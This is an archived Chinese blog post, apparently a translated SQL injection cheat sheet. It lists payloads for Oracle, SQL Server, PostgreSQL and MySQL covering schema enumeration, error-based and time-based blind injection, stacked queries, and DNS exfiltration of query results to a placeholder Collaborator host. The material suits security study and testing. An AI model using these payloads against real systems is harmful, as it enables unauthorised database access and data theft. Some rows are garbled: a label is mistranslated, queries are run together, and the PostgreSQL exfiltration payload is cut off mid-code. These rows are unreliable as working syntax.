---
title: SQL注入速查表
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/b30834
published_at: '2025-02-22'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- SQL注入
- Oracle
- PostgreSQL
- MySQL
- Microsoft
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:d5ea521267cd8d6fd55532f0909ecb938e912dd7e74d99c812e43b3200394627
---

> **原文标题**：SQL注入速查表
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/b30834>
> **发布日期**：2025-02-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![SQL注入速查表](./images/01.webp)

![Blur image](./images/01.webp)

Feb 22, 2025

12 min

中文

[SQL注入](/tags/sql%E6%B3%A8%E5%85%A5/) /

[Oracle](/tags/oracle/) /

[PostgreSQL](/tags/postgresql/) /

[MySQL](/tags/mysql/) /

[Microsoft](/tags/microsoft/)

此SQL注入速查表包含一些有用语法的示例，您可以使用这些示例执行SQL注入攻击时经常出现的各种任务。

## 字符串连接

您可以将多个字符串连接在一起以形成单个字符串。

| Oracle | `'foo'||'bar'` |
| --- | --- |
| Microsoft | `'foo'+'bar'` |
| PostgreSQL | `'foo'||'bar'` |
| MySQL | `'foo' 'bar'`[注意字符串之间的空格] `CONCAT ('foo'，'bar')` |

## 子串

可以从指定的偏移量和指定的长度提取字符串的一部分。注意，偏移索引是从1开始的。下面的每个表达式都将返回字符串`ba`。

| Oracle简介 | `SUBSTR('foobar', 4, 2)` |
| --- | --- |
| Microsoft | `SUBSTRING('foobar', 4, 2)` |
| PostgreSQL | `SUBSTRING('foobar', 4, 2)` |
| MySQL | `SUBSTRING('foobar', 4, 2)` |

## 注释

您可以使用注释来截断查询并删除原始查询中跟在输入之后的部分。

| Oracle简介 | `--comment` |
| --- | --- |
| Microsoft | `--comment/*comment*/` |
| PostgreSQL | `--comment/*comment*/` |
| MySQL | `#评论` `-- comment`[注意双破折号后的空格] `/*comment*/` |

## 数据库版本

您可以查询数据库以确定其类型和版本。在制定更复杂的攻击时，此信息非常有用。

| Oracle简介 | `SELECT banner FROM v$versionSELECT version FROM v$instance` |
| --- | --- |
| Microsoft | `SELECT @@version` |
| PostgreSQL | `SELECT version()` |
| MySQL | `SELECT @@version` |

## 数据库内容

可以列出数据库中存在的表以及这些表包含的列。

| Oracle简介 | `SELECT * FROM all_tablesSELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'` |
| --- | --- |
| Microsoft | `SELECT * FROM information_schema.tablesSELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| PostgreSQL | `SELECT * FROM information_schema.tablesSELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| MySQL | `SELECT * FROM information_schema.tablesSELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |

## 条件错误

您可以测试单个布尔条件，如果条件为真，则触发数据库错误。

| Oracle简介 | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` |
| --- | --- |
| Microsoft | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END` |
| PostgreSQL | `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)` |
| MySQL | `SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')` |

## 通过可见的错误消息提取数据

您可能会引发泄漏恶意查询返回的敏感数据的错误消息。

| Microsoft | `SELECT 'foo' WHERE 1 = (SELECT 'secret') > Conversion failed when converting the varchar value 'secret' to data type int.` |
| --- | --- |
| PostgreSQL | `SELECT CAST((SELECT password FROM users LIMIT 1) AS int) > invalid input syntax for integer: "secret"` |
| MySQL | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret'))) > XPATH syntax error: '\secret'` |

## 批处理（或堆叠）查询

可以使用批处理查询连续执行多个查询。请注意，在执行后续查询时，不会将结果返回给应用程序。因此，这种技术主要用于与盲漏洞相关的漏洞，您可以使用第二个查询来触发DNS查找，条件错误或时间延迟。

| Oracle简介 | `Does not support batched queries.` |
| --- | --- |
| Microsoft | `QUERY-1-HERE; QUERY-2-HEREQUERY-1-HERE QUERY-2-HERE` |
| PostgreSQL | `QUERY-1-HERE; QUERY-2-HERE` |
| MySQL | `QUERY-1-HERE; QUERY-2-HERE` |

注意

对于MySQL，批处理查询通常不能用于SQL注入。但是，如果目标应用程序使用某些PHP或Python API与MySQL数据库进行通信，则有时可能会出现这种情况。

## 时间延迟

处理查询时，可能会导致数据库中出现时间延迟。以下内容将导致10秒的无条件时间延迟。

| Oracle简介 | `dbms_pipe.receive_message(('a'),10)` |
| --- | --- |
| Microsoft | `WAITFOR DELAY '0:0:10'` |
| PostgreSQL | `SELECT pg_sleep(10)` |
| MySQL | `SELECT SLEEP(10)` |

## 条件时滞

您可以测试单个布尔条件，如果条件为真，则触发时间延迟。

| Oracle简介 | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` |
| --- | --- |
| Microsoft | `IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'` |
| PostgreSQL | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END` |
| MySQL | `SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')` |

## DNS查找

您可以使数据库对外部域执行DNS查找。为此，您需要使用[Burp Collaborator ↗](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
生成一个将用于攻击的唯一Burp Collaborator子域，然后轮询Collaborator服务器以确认发生了DNS查找。

| Oracle简介 | (XXE)触发DNS查找的漏洞。该漏洞已被修补，但存在许多未修补的Oracle安装：`SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`以下技术适用于完全修补的Oracle安装，但需要提升的权限：`SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` |
| --- | --- |
| Microsoft | `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'` |
| PostgreSQL | `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'` |
| MySQL | 以下技术仅适用于Windows：`LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')` `SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'` |

## DNS查找与数据泄漏

您可以使数据库对包含插入查询结果的外部域执行DNS查找。为此，您需要使用[Burp Collaborator ↗](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
生成一个用于攻击的唯一Burp Collaborator子域，然后轮询Collaborator服务器以检索任何DNS交互的详细信息，包括泄露的数据。

| Oracle简介 | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual` |
| --- | --- |
| Microsoft | `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')` |
| PostgreSQL | `create OR replace function f() returns void as $$declare c text;declare p text;beginSELECT into p (SELECT YOUR-QUERY-HERE);c := ‘copy (SELECT ‘’’’) to program ‘’nslookup ' |
| MySQL | The following technique works on Windows only: `SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'` |
